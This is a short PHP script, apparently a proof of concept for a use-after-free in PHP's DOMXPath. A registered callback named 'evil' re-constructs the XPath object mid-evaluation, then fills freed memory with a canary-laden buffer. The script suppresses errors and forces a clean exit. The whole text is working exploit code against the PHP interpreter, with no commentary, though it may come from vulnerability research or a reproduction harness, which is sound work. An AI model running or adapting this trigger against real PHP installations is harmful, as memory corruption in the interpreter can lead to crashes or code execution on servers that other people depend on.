<?php
error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
$canary = $canary_hex ? hex2bin($canary_hex) : str_repeat("\x41", 8);
$canary_len = strlen($canary);

$doc = new DOMDocument();
$doc->loadXML('<root><a>1</a></root>');
$xpath = new DOMXPath($doc);
$xpath->registerNamespace('php', 'http://php.net/xpath');
$xpath->registerPhpFunctions();
$GLOBALS['xpath'] = $xpath;

$d2 = new DOMDocument();
$d2->loadXML('<other/>');
$GLOBALS['d2'] = $d2;

$textNode = $d2->createTextNode("X");
$GLOBALS['textNode'] = $textNode;

$content = str_repeat("\x00", 16) . $canary . str_repeat("\x00", 375 - 16 - $canary_len);
$GLOBALS['content'] = $content;

register_shutdown_function(function() { exit(0); });

function evil($v = null) {
    $GLOBALS['xpath']->__construct($GLOBALS['d2']);
    $GLOBALS['textNode']->data = $GLOBALS['content'];
    return 'z';
}

$xpath->evaluate('php:function("evil")');
exit(0);
